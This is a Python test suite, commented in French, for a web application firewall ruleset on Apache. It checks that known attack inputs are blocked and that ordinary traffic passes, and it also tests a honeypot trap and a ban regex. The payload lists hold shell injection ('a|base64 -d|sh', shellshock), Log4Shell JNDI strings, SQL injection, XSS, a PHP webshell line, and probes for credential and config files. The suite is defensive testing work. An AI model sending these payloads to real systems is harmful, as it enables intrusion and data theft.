# SPDX-License-Identifier: GPL-3.0-or-later
"""Recette V0.4.48 : lacunes relevées avec les essais OWASP CRS, en-têtes, fichiers cachés et pièges, sur Apache réel."""
import re
import time
import unittest
from urllib.parse import quote

import test_v079

sg8g, ROOT = test_v079.sg8g, test_v079.ROOT
Q = lambda text: '/?x=' + quote(text, safe='')
# Paramètre ou chemin, d'après les essais CRS 4.32 (Apache-2.0) : formes qui passaient en 0.4.47.
PARAMS = ('cat /etc/pa[s]swd', ';find /etc -name passwd', '() { :;}; id', '/usr/bin/perl -e x', 'a|base64 -d|sh', '{cat,/etc/passwd}', 'ls -la /', 'bash -c "id"',
          '("system")("id")', "(system)('id')", '<? exec("id")', 'chr(115).chr(121)', 'get_defined_vars()[0]', '$_x[0](1)', 'eval($a)',
          'ja&tab;vascript:', '[][(![]+[])[+[]]]', 'window["alert"](1)', 'document/**/.cookie', '__proto__[a]=1', 'alert(1)', '" onzoom=', 'a.constructor.prototype',
          "x' or sqlite_version()--", ';INSERT INTO t VALUES (1)', "'a'!='b", 'select a from wp_users', 'concat(0x7e,version())', '1.e(ascii', 'exec xp_cmdshell', '1 or true',
          '/etc/subuid', '/proc/version', '/var/log/apache2/x', 'http://host.docker.internal/', 'http://a.oast.fun/', 'http://45.1.2.3/s.txt', 'GET /a HTTP/1.1')
PATHS = ("/?id=12'", '/?file=wp-config.php', '/?cmd=id', '/.cache/x', '/.docker/config', '/.codex/config.toml', '/.bashrc', '/config.prod.json', '/wp-config_old', '/debian.cnf',
         '/WEB-INF/web.xml', '/dump.sql.7z', '/app/etc/env.php', '/alfa.php', '/wp-content/plugins/hellopress/wp_filemanager.php')
SEARCHES = ('split system (3 unités)', "l'or massif (18 carats)", 'alerte(s) prix', 'alert(s)', 'select a gift from france', 'cat & dog', 'union européenne', 'more / less', 'find a shop',
            "offre l'onglet = 3", 'sort by price', 'host / hôte', 'document (pdf)', 'parent, enfant', 'window (double vitrage)', "taille 12'", 'php 8.5', 'group by theme', 'set (6 pièces)',
            'body.fit', 'prix: 10$ (HT)', 'echo - dot', 'head & shoulders', 'make-up (rouge)', 'confirmation', 'top.', 'self-control')
LEGIT_PATHS = ('/.well-known/acme-challenge/a', '/.well-known/assetlinks.json', '/formation/.net-core', '/config.json', '/config.js', '/app/', '/my.cnf-guide', '/shell-gas/',
               '/admin-backup-guide', '/?page=2&id=12', '/?file=catalogue.pdf', '/?img=/uploads/a.jpg', '/?url=https%3A%2F%2Fwww.exemple.fr%2Fa')
COOKIES = ['_ga=GA1.1.1234567890.1700000000; _gid=GA1.2.3; _fbp=fb.1.1700000000000.123456; _gcl_au=1.1.99.17',
 'cookie_consent=%7B%22stamp%22%3A%22abc%3D%3D%22%2C%22necessary%22%3Atrue%2C%22preferences%22%3A%281%29%2C%22marketing%22%3Afalse%2C%22ver%22%3A1%2C%22utc%22%3A1700000000000%2C%22region%22%3A%22fr%22%7D',
 'PrestaShop-0123456789abcdef0123456789abcdef=def50200ab3cde%2Bx%3D; PHPSESSID=abc123',
 'wordpress_test_cookie=WP%20Cookie%20check; wp-settings-1=libraryContent%3Dbrowse%26editor%3Dtinymce; wp-settings-time-1=1700000000',
 'woocommerce_items_in_cart=1; woocommerce_cart_hash=ab12; wp_woocommerce_session_ab=t_1%7C%7C1700%7C%7C16%7C%7Cabc',
 'sbjs_current=typ%3Dorganic%7C%7C%7Csrc%3Dgoogle%7C%7C%7Cmdm%3Dorganic%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29; '
 'sbjs_udata=vst%3D1%7C%7C%7Cuip%3D%28none%29%7C%7C%7Cuag%3DMozilla%2F5.0%20%28X11%3B%20Linux%29',
 '_pk_ref.1.ab=%5B%22%22%2C%22%22%2C1700%2C%22https%3A%2F%2Fwww.google.com%2F%22%5D; _pk_id=x',
 'axeptio_cookies={%22$$token%22:%22abc%22%2C%22$$date%22:%222026%22%2C%22$$completed%22:true}',
 'tarteaucitron=!gtag=true!youtube=wait',
 'euconsent-v2=CPxABcAPxABcAAHABBENC5CgAAAAAAAA.YAAAAAAAAAA',
 'laravel_session=eyJpdiI6IktmYw%3D%3D; XSRF-TOKEN=eyJ',
 'a=%zz; b=100%',
 'list=a%3A2%3A%7Bi%3A0%3Bs%3A1%3A%22a%22%3Bi%3A1%3Bs%3A1%3A%22b%22%3B%7D',
 'last=select%20size; q=union%20europ%C3%A9enne; m=sleep%20(deluxe)']
REFERERS = ['https://www.google.com/',
 'https://www.bing.com/search?q=l%27atelier%20(paris)%20&form=QBLH',
 'https://t.test/?s=caf%C3%A9%20%26%20th%C3%A9',
 'https://www.facebook.com/l.php?u=https%3A%2F%2Ft.test%2F&h=AT',
 'https://t.test/recherche?s=select%20union%20sleep',
 'android-app://com.google.android.gm/',
 'https://duckduckgo.com/',
 'https://t.test/wp-admin/post.php?post=12&action=edit',
 'https://t.test/?utm_campaign={{campaign.name}}&x=${gclid}']
HEADERS = [('Cookie', 'x=${jndi:ldap://a.b/x}'),
 ('User-Agent', '${${lower:j}ndi:ldap://x}'),
 ('User-Agent', '() { :;}; /bin/bash -c id'),
 ('Referer', "https://x/?a=1' union select 1,2-- -"),
 ('Referer', 'https://x/?a=%3Cscript%3Ealert(1)%3C/script%3E'),
 ('User-Agent', "x' AND SLEEP(5)-- -"),
 ('Cookie', 'u=O%3A8%3A%22Evil_A%22%3A1%3A%7B'),
 ('Referer', 'http://abc.oast.fun/'),
 ('User-Agent', '<?php system($_GET[1]);?>'),
 ('Cookie', 'id=1%27%20union%20all%20select%20null')]


class Lacunes(test_v079.ApacheReel):
    OPTIONS, PORT = list(sg8g.DEFAULT_OPTIONS) + ['honeypot'], 18248

    def header(self, name, value):
        return self.status('/', ua=value) if name == 'User-Agent' else self.status('/', **{name: value})

    def rules(self):
        time.sleep(.2)  # Apache écrit le journal juste après avoir répondu.
        return re.findall(r'\|((?:8G|SG)-[A-Z0-9-]+)\|-', (self.tmp / 'blocked.log').read_text(errors='replace'))

    def test_lacunes_fermees(self):
        self.assertEqual([], [text for text in PARAMS if self.status(Q(text)) != 403])
        self.assertEqual([], [path for path in PATHS if self.status(path) != 403])

    def test_recherches_et_chemins_ordinaires(self):
        self.assertEqual([], [text for text in SEARCHES if self.status(Q(text)) == 403])
        self.assertEqual([], [path for path in LEGIT_PATHS if self.status(path) == 403])

    def test_entetes(self):
        self.assertEqual([], [item for item in HEADERS if self.header(*item) != 403])
        self.assertEqual([], [text for text in COOKIES if self.header('Cookie', text) == 403])
        self.assertEqual([], [text for text in REFERERS if self.header('Referer', text) == 403])

    def test_pieges(self):
        self.assertEqual(403, self.status('/admin-backup/'))
        self.assertEqual(403, self.status('/wso.php'))  # avant 8G, qui le refuserait aussi
        self.assertEqual(['SG-TRAP', 'SG-WEBSHELL'], self.rules()[-2:])
        # Image cachée sur un autre site : le visiteur ne tombe pas dans le piège, la porte dérobée reste refusée.
        self.assertNotEqual(403, self.status('/admin-backup/', Sec_Fetch_Site='cross-site'))
        self.assertEqual(403, self.status('/wso.php', Sec_Fetch_Site='cross-site'))
        self.assertNotIn(self.rules()[-1], ('SG-TRAP', 'SG-WEBSHELL'))


class Panneau(unittest.TestCase):
    def test_piege_facultatif(self):
        self.assertNotIn('honeypot', sg8g.DEFAULT_OPTIONS)
        raw = (ROOT / 'app' / '8g.rules').read_text()
        self.assertNotIn('admin-backup', sg8g.render(raw, list(sg8g.DEFAULT_OPTIONS)))
        for name in ('index.php', 'view.php'):
            self.assertIn("'honeypot' =>", (ROOT / 'panel' / name).read_text())

    def test_jail_piege(self):
        guide = (ROOT / 'panel' / 'autoban.php').read_text()
        block = guide.split("'id' => 'piege'")[1].split("'id' => 'verification'")[0]
        self.assertIn('enabled = false', block)
        self.assertIn('Disallow: /admin-backup/', block)
        regex = re.search(r'^failregex = (.+)$', block, re.M).group(1).replace('<IP4>', r'(?P<ip>[0-9.]+)')
        line = 'SG8G|2026-12-23T22:00:00+0100|a.test|203.0.113.7|{}|-|-|GET|/wso.php|403|"/wso.php"|"x"'
        self.assertEqual('203.0.113.7', re.search(regex, line.format('SG-TRAP')).group('ip'))
        self.assertTrue(re.search(regex, line.format('SG-WEBSHELL')))
        self.assertIsNone(re.search(regex, line.format('SG-PROBE')))

    def test_catalogue(self):
        own = {r['id']: r['family'] for r in sg8g.rules_catalogue((ROOT / 'app' / '8g.rules').read_text())}
        self.assertEqual(['SMALLGUARD'] * 3 + ['FILES'], [own[k] for k in ('SG-HEADERS', 'SG-WEBSHELL', 'SG-TRAP', 'SG-HIDDEN')])
        self.assertEqual(54, sum(family != '8G' for family in own.values()))


if __name__ == '__main__':
    unittest.main()
